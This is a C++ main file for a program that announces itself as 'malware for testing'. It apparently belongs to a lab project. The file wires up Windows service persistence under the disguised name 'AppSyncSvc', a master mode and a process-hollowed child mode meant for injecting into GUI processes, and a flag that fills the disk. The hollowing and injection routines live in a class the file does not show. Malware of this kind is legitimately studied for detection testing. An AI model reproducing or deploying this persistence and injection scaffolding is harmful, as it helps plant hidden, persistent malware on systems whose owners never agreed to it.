#include "../include/SystemMonitor.h"
#include "../include/Config.h"
#include <iostream>
#include <cstring>
#include <cstdio>
#include <cstdlib>
#include <winsvc.h>

// El binario se enlaza como GUI (necesario para inyectar en procesos GUI),
// asi que la consola no existe: se crea solo si se pide con --console.
static void EnableConsole() {
    if (!AllocConsole()) {
        return;
    }
    FILE* f = nullptr;
    freopen_s(&f, "CONOUT$", "w", stdout);
    freopen_s(&f, "CONOUT$", "w", stderr);
    freopen_s(&f, "CONIN$", "r", stdin);
}

// ==================== MODO SERVICIO ====================
// Sin esto el SCM arrancaba el .exe y lo mataba a los 30 s con el error 1053
// ("no respondio de forma oportuna"), asi que la persistencia via servicio
// nunca llegaba a estar activa.

static SERVICE_STATUS_HANDLE g_statusHandle = NULL;
static SERVICE_STATUS g_status = {};
static volatile LONG g_serviceStop = 0;
static bool g_serviceMode = false;

static void ReportServiceStatus(DWORD state, DWORD exitCode = NO_ERROR, DWORD waitHint = 0) {
    if (!g_statusHandle) {
        return;
    }
    g_status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    g_status.dwCurrentState = state;
    g_status.dwWin32ExitCode = exitCode;
    g_status.dwWaitHint = waitHint;
    g_status.dwControlsAccepted =
        (state == SERVICE_RUNNING) ? (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN) : 0;
    g_status.dwCheckPoint = 0;
    SetServiceStatus(g_statusHandle, &g_status);
}

static DWORD WINAPI ServiceControlHandler(DWORD control, DWORD, LPVOID, LPVOID) {
    if (control == SERVICE_CONTROL_STOP || control == SERVICE_CONTROL_SHUTDOWN) {
        ReportServiceStatus(SERVICE_STOP_PENDING, NO_ERROR, 5000);
        InterlockedExchange(&g_serviceStop, 1);
    }
    return NO_ERROR;
}

static int RunApp();

static void WINAPI ServiceMain(DWORD, LPWSTR*) {
    g_statusHandle = RegisterServiceCtrlHandlerExW(L"AppSyncSvc", ServiceControlHandler, NULL);
    if (!g_statusHandle) {
        return;
    }
    ReportServiceStatus(SERVICE_START_PENDING, NO_ERROR, 5000);
    g_serviceMode = true;
    ReportServiceStatus(SERVICE_RUNNING);
    RunApp();
    ReportServiceStatus(SERVICE_STOPPED);
}

static int RunApp() {
    try {
        SystemMonitor monitor;
        if (Config::ChildMode) {
            // Copia inyectada: no instala persistencia ni vuelve a inyectar.
            monitor.RunAsHollowed();
        } else {
            monitor.RunAsMaster();
        }

        if (!g_serviceMode) {
            std::cout << "\n[SYSTEM] Press Ctrl+C to stop..." << std::endl;
        }

        while (monitor.IsRunning()) {
            if (InterlockedCompareExchange(&g_serviceStop, 1, 1) == 1) {
                monitor.Stop();
                break;
            }
            Sleep(1000);
        }
    } catch (const std::exception& e) {
        std::cerr << "[EXCEPTION] " << e.what() << std::endl;
        return 1;
    }

    std::cout << "[SYSTEM] Shutdown completed" << std::endl;
    return 0;
}

int main(int argc, char* argv[]) {
    bool wantConsole = false;
    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--lab") == 0) {
            Config::LabMode = true;
        } else if (std::strcmp(argv[i], "--hollowed") == 0) {
            Config::ChildMode = true;
        } else if (std::strcmp(argv[i], "--console") == 0) {
            wantConsole = true;
        } else if (std::strcmp(argv[i], "--fill-mb") == 0 && i + 1 < argc) {
            int value = std::atoi(argv[++i]);
            if (value < 0) value = 0;
            if (value > 1024) value = 1024;   // tope duro: no dejar el disco seco
            Config::FillMB = value;
        }
    }
    if (wantConsole) {
        EnableConsole();
    }

    // Si nos lanza el SCM, StartServiceCtrlDispatcher toma el control y no
    // vuelve hasta que el servicio se detiene. Si no, falla con 1063 y seguimos
    // como aplicacion normal.
    SERVICE_TABLE_ENTRYW table[] = {
        { const_cast<LPWSTR>(L"AppSyncSvc"), ServiceMain },
        { NULL, NULL }
    };
    if (StartServiceCtrlDispatcherW(table)) {
        return 0;
    }

    std::cout << "=== MALWARE FOR TESTING ===" << std::endl;
    std::cout << "[MODE] " << (Config::ChildMode ? "hollowed child" : "master")
              << (Config::LabMode ? " | lab" : "") << std::endl;

    return RunApp();
}
